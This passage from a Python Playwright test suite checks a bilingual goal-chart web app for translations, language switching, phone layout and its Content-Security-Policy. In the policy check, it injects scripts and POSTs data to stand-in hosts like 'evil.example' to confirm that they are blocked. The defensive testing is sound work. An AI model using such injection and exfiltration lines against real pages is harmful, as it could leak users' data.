    if os.environ.get('GITHUB_REPOSITORY', '').endswith('/harada-2027') and set(site_files(w.new)) != set(OLD_FILES):      # running from the publish button
        assert 'site-files.txt' in read(w.live, '.github/workflows/publish-live.yml'), 'publish-live.yml in harada-2027 is out of date: it would leave out pages. Update that file first.'
    for line in read(w.new, 'tests/requirements.txt').splitlines() if os.path.isfile(os.path.join(w.new, 'tests/requirements.txt')) else []:
        assert not re.match(r'\w', line) or '==' in line, f'tests/requirements.txt: {line} has no fixed version'

@check('Security policy blocks foreign code and foreign addresses', basic=False)
def policy(w):
    policies = {re.search(r'Content-Security-Policy" content="([^"]+)"', read(w.new, p))[1] for p in ('index.html', 'nl/index.html', 'en/index.html')}; assert len(policies) == 1, 'The three pages have different security policies'
    found = dict(x.strip().split(' ', 1) for x in re.search(r'Content-Security-Policy" content="([^"]+)"', read(w.new, 'index.html'))[1].split(';')); same(found, POLICY, 'The security policy in index.html changed')
    w.log_url = FAKE_LOG; a = w.device(connect=False); a.unroute('https://accounts.google.com/**')
    a.context.route('https://accounts.google.com/**', lambda x: x.fulfill(content_type='text/javascript', body='window.hacked=2'))
    a.evaluate("""()=>{const s=document.createElement('script');s.textContent='window.hacked=1';document.body.append(s);window.r=[];
      const g=document.createElement('script');g.src='https://accounts.google.com/o/oauth2/revoke?callback=evil';document.body.append(g);
      for(const u of ['https://evil.example/','https://script.google.com/macros/s/OTHER/exec','https://www.googleapis.com/gmail/v1/users/me/messages'])fetch(u,{mode:'no-cors',method:'POST',body:'x'}).then(()=>r.push('sent'),()=>r.push('blocked'))}""")
    a.wait_for_function('()=>window.r.length==3'); a.wait_for_timeout(300); assert a.evaluate('()=>[window.hacked||0,...window.r]') == [0, 'blocked', 'blocked', 'blocked'] and w.log == [] and not [u for u in w.leaks if 'evil' in u]
    a.goto(w.origin + '/privacy.html'); a.set_content(f'<iframe src="{w.url}"></iframe>'); f = a.frame_locator('iframe'); f.locator('text=in its own tab').wait_for(); assert f.locator('#hm-grid').count() == 0

# ===================================================== languages
@check('Dutch: every text has a translation, and nothing is left over')
def translations(w):
    code, nl = read(w.new, 'app.js'), dutch(w.new)
    used = {json.loads('"' + k.replace("\\'", "'").replace('"', '\\"') + '"') for k in re.findall(r"\bT\('((?:[^'\\]|\\.)*)'", code)} - {'text'}
    used |= {json.loads('"' + v + '"') for v in re.findall(r"T\((?:v|x\.done|y\.done)\|\|'([^']+)'\)", code)} | {'Behind', 'On track', 'Ahead', 'Reached', 'Not reached', 'Theme', 'Pillar name', 'Chart title'} | set('Start Jan Feb Mar Apr May Jun Jul Aug Sep Oct Nov Dec'.split())
    used |= {e for e in re.findall(r"'(Chart created|Chart saved from this browser|Data imported, [^']+|Chart reset, [^']+)'", code)}
    assert not used - set(nl), f'No Dutch text in lang-nl.js for: {sorted(used - set(nl))}'
    assert not set(nl) - used, f'In lang-nl.js but not used in app.js: {sorted(set(nl) - used)}'
    for k, v in nl.items():
        assert v.strip() and '"' not in v and '<' not in v, f'Not allowed in a Dutch text: {v}'
        assert set(re.findall(r'\{\d\}', k)) == set(re.findall(r'\{\d\}', v)), f'The parts between {{ }} differ: {k}'
    loose = re.findall(r"(?:say|iomsg)\('[^']+|set\('error','[^']+", code); assert not loose, f'Text without translation: {loose}'
    assert 'PILLARS_NL' in read(w.new, 'config.js')

@check('Dutch: no English is left anywhere on the screen')
def no_english(w):
    # Every translation is replaced by its marked version. Text on screen without a mark was forgotten.
    marked = 'window.HARADA_NL=' + json.dumps({k: ('\u27e6' + v + '\u27e7') for k, v in dutch(w.new).items()})
    s = sample(4); mine = ' '.join([s['theme'], 'Balance Calm Second Mijn chart ann@example.com TEST NL EN English Nederlands', re.search(r'PILLARS_NL: \[(.*?)\]', read(w.new, 'config.js'), re.S)[1]] + [p['name'] + ' ' + p['attentionPoint'] + ' '.join(a['text'] for a in p['actions']) + ' '.join(x['plan'] for x in p['stars'].values()) for p in s['pillars']])
    look = """mine=>{const bad=new Set(),ok=t=>{t=t.replace(/\u27e6[^\u27e6\u27e7]*(\u27e6[^\u27e6\u27e7]*\u27e7[^\u27e6\u27e7]*)*\u27e7/g,' ');return (t.match(/[A-Za-z]{2,}/g)||[]).every(x=>mine.includes(x));};
      const it=document.createTreeWalker(document.getElementById('hm-app'),NodeFilter.SHOW_TEXT);while(it.nextNode())if(!it.currentNode.parentElement.closest('#hm-iota,#hm-logb h3')&&!ok(it.currentNode.data))bad.add(it.currentNode.data.trim());
      for(const e of document.querySelectorAll('#hm-app *'))for(const a of ['title','aria-label','placeholder'])if(e.hasAttribute(a)&&!ok(e.getAttribute(a)))bad.add(a+': '+e.getAttribute(a));return [...bad].slice(0,8);}"""
    for phone in (False, True):
        a = w.device(connect=False, url=w.origin + '/nl/', viewport={'width': 390 if phone else 1300, 'height': 900}); a.context.route('**/lang-nl.js*', lambda r: r.fulfill(content_type='text/javascript; charset=utf-8', body=marked)); a.reload()
        see = lambda where: same(a.evaluate(look, mine), [], f'Not translated ({where})')
        see('start')
        if phone: a.click('#hm-nav [data-v="more"]')
        w.load(a, s); see('after import'); a.click('#hm-exp'); a.click('#hm-log summary'); a.wait_for_selector('#hm-logb li'); a.click('#hm-reset')
        see('export and log')
        w.menu(a); see('menu, not connected'); a.click('[data-m="close"]'); a.click('[data-g="connect"]'); a.wait_for_function("()=>(document.getElementById('hd')||{}).className==='ok'"); w.menu(a); a.fill('#hd-new', 'Second'); a.click('[data-m="del"]'); see('menu, connected'); a.click('[data-m="close"]')
        if phone: a.click('#hm-nav [data-v="score"]')
        for m in ('0', '1', '3', '12'):
            a.select_option('#hm-month', m); a.click('.hm-chip[data-p="0"]'); see(f'month {m}')
        a.select_option('#hm-month', '0'); a.click('#hm-star3'); see('moving a star')

@check('Languages: /nl and /en work, and switching keeps your edits, sign-in and place')
def languages(w):
    for path, lang, word in (('/nl', 'nl', 'Verbind Google Drive'), ('/nl/', 'nl', 'Verbind Google Drive'), ('/en', 'en', 'Connect Google Drive'), ('/en/', 'en', 'Connect Google Drive')):
        a = w.device(connect=False, url=w.origin + path); assert a.evaluate('()=>document.documentElement.lang') == lang and word in a.inner_text('#hd-btns') and a.url == w.origin + path.rstrip('/') + '/', path
        a.goto(w.url); assert word in a.inner_text('#hd-btns'), 'The normal address should remember the language'
    b = w.device(connect=False, locale='nl-BE'); assert 'Verbind' in b.inner_text('#hd-btns'), 'A Dutch browser should start in Dutch'
    a = w.device(url=w.origin + '/en/'); assert a.input_value('#hm-name') == 'Health'; a.fill('#hm-t0', 'Run'); a.click('#hm-star0'); a.fill('#hm-plan', 'typed just before switching'); a.click('.hm-chip[data-p="0"]')
    a.click('#hd-lang [data-l="nl"]'); w.until(a, 'Bewaard in'); assert a.url.endswith('/nl/')
    assert a.input_value('#hm-plan') == 'typed just before switching' and w.chart()['pillars'][0]['stars'], 'The last edit is gone'
    first = json.loads(w.files()[0]['body']); assert a.input_value('#hm-name') == 'Gezondheid' and first['pillars'][0]['name'] == 'Health', 'Standard names are translated on screen only'
    a.click('#hm-s0 [data-v="Ahead"]'); a.click('#hm-spot [data-v="Not reached"]'); assert 'Niet gehaald' in a.inner_text('#hm-spot') and 'Voorop' in a.inner_text('#hm-s0')
    w.until(a, 'Bewaren'); w.until(a, 'Bewaard in'); c = w.chart()
    assert 'Ahead' in c['pillars'][0]['actions'][0]['scores'].values() and [x['done'] for x in c['pillars'][0]['stars'].values()] == ['Not reached'] and all('actieplan' not in x['w'] for x in c['log']), 'Charts must be stored without language'
    a.click('#hm-log summary'); a.wait_for_selector('#hm-logb li'); t = a.inner_text('#hm-logb'); assert 'Gezondheid: actieplan' in t and 'Niet gehaald' in t and 'spotlight' not in t, t
    a.select_option('#hm-month', '5'); a.click('.hm-chip[data-p="6"]'); a.click('#hd-lang [data-l="en"]'); w.until(a, 'Saved in'); assert a.input_value('#hm-month') == '5' and a.input_value('#hm-name') == 'Learn'
    a.goto(w.origin + '/harada-2027-test/nl/'); assert a.locator('.hd-test').count() == 1 and a.input_value('#hm-t0') == '', 'The Dutch test page must use test data'
    a.goto(w.origin + '/nl/'); assert a.get_attribute('#ft-p', 'href').endswith('/nl/privacy.html'); a.click('#ft-p'); assert 'Privacybeleid' in a.inner_text('h1'); a.click('text=English'); assert 'Privacy policy' in a.inner_text('h1')

# ===================================================== phone
@check('Phone: all tabs work, nothing falls off the screen')
def phone(w):
    a = w.device(connect=False, viewport={'width': 390, 'height': 844}, has_touch=True, is_mobile=True, device_scale_factor=2)
    a.tap('#hm-nav [data-v="more"]'); w.load(a, sample(4)); w.connect(a); a.tap('#hm-nav [data-v="chart"]')
    assert a.locator('.hm-tile').count() == 9 and a.locator('.hm-tile[data-p="0"] .hm-box i').count() == 8
    a.tap('.hm-tile[data-p="1"]'); assert a.is_visible('#hm-t0') and not a.is_visible('#hm-ov'); a.tap('#hm-s0 [data-v="Ahead"]'); w.saved(a)
    a.tap('[data-a="next"]'); assert 'Kitchen' in a.inner_text('.hm-chip.on')
    a.tap('#hm-nav [data-v="plans"]'); assert a.is_visible('#hm-trk') and not a.is_visible('#hm-ov') and not a.is_visible('#hm-ed')
    for lang, width in ((l, x) for l in ('en', 'nl') for x in (320, 360, 390)):
        a.set_viewport_size({'width': width, 'height': 740})
        if a.get_attribute('html', 'lang') != lang: a.tap(f'#hd-lang [data-l="{lang}"]'); a.wait_for_function("()=>(document.getElementById('hd')||{}).className==='ok'")
        for v in ('chart', 'score', 'plans', 'more'):
            a.tap(f'#hm-nav [data-v="{v}"]'); assert a.evaluate('()=>document.documentElement.scrollWidth') == width, f'{v} ({lang}) is too wide on a {width} px screen'
            small = a.evaluate("""()=>[...document.querySelectorAll('button,select,textarea,input')].filter(x=>x.offsetParent&&x.type!=='file'&&!x.matches('.hm-m,.hm-ts button,.hm-c')&&x.getBoundingClientRect().height<30).map(x=>x.outerHTML.slice(0,90))""")
            assert not small, f'Too small to tap: {small}'


def pictures(browser, new, live, out):
    """Screenshots of the main screens, so a change in looks can be checked at a glance."""
    w = World(browser, new, live)
    try:
        a = w.device(connect=False); w.load(a, sample(4)); w.connect(a); a.select_option('#hm-month', '1'); a.screenshot(path=f'{out}/computer.png', full_page=True)
        m = w.device(viewport={'width': 390, 'height': 844}, has_touch=True, is_mobile=True, device_scale_factor=2)
        for v in ('chart', 'score', 'plans', 'more'): m.tap(f'#hm-nav [data-v="{v}"]'); m.screenshot(path=f'{out}/phone-{v}.png')
        a.click('#hd-lang [data-l="nl"]'); w.until(a, 'Bewaard'); w.menu(a); a.screenshot(path=f'{out}/computer-nl.png', full_page=True); m.tap('#hm-nav [data-v="chart"]'); m.tap('#hd-lang [data-l="nl"]'); w.until(m, 'Bewaard')
        for v in ('chart', 'score', 'plans', 'more'): m.tap(f'#hm-nav [data-v="{v}"]'); m.screenshot(path=f'{out}/phone-{v}-nl.png')
    finally: w.close()


def main():
    ap = argparse.ArgumentParser(); ap.add_argument('--new', default='.'); ap.add_argument('--live', required=True); ap.add_argument('--only', default='all', choices=['all', 'basic']); ap.add_argument('--report', default='report'); ap.add_argument('--match', default='')
    o = ap.parse_args(); new, live = os.path.abspath(o.new), os.path.abspath(o.live); os.makedirs(o.report, exist_ok=True)
    rows, failed = [], []
    print(f'New version: data format {version(new)}. Live version: data format {version(live)}.\n')
    with sync_playwright() as pw:
        browser = pw.chromium.launch()
        for title, basic, fn in CHECKS:
            if (o.only == 'basic' and not basic) or (o.match and o.match not in fn.__name__): continue
            start, error = time.time(), None
            for attempt in (1, 2):                       # one retry: a slow machine is not a bug, but it is reported
                w = World(browser, new, live); error = None
                try:
                    fn(w)
                    assert not w.errors, f'Errors on the page: {w.errors[:3]}'
                except Exception as e:
                    error = (str(e) or 'the result was not as expected') + '\n' + ''.join(traceback.format_tb(e.__traceback__)[1:2])
                    for i, c in enumerate(w.contexts):
                        for p in c.pages:
                            try: p.screenshot(path=f'{o.report}/FAILED-{fn.__name__}-{i + 1}.png')
                            except Exception: pass
                finally: w.close()
                if not error: break
            state = 'FAILED' if error else 'passed' if attempt == 1 else 'passed on the second try'
            print(f'{"✗" if error else "✓"} {title}: {state} ({time.time() - start:.1f}s)', flush=True)
            if error: print('    ' + error.replace('\n', '\n    '), flush=True); failed.append((title, error))
            rows.append((title, state))
        try: pictures(browser, new, live, o.report)
        except Exception as e: print('No screenshots:', e)
        browser.close()
    result = f'{len(rows) - len(failed)} of {len(rows)} checks passed'
    lines = [f'## {"❌ Not published: " if failed else "✅ "}{result}', '', '| Check | Result |', '|---|---|'] + [f'| {t} | {"❌ **failed**" if s == "FAILED" else "✅ " + s} |' for t, s in rows]
    for t, e in failed: lines += ['', f'### {t}', '```', e.strip()[:1500], '```']
    text = '\n'.join(lines) + '\n'
    with open(f'{o.report}/report.md', 'w', encoding='utf-8') as f: f.write(text)
    if os.environ.get('GITHUB_STEP_SUMMARY'):
        with open(os.environ['GITHUB_STEP_SUMMARY'], 'a', encoding='utf-8') as f: f.write(text)
    print('\n' + result); sys.exit(1 if failed else 0)

if __name__ == '__main__': main()
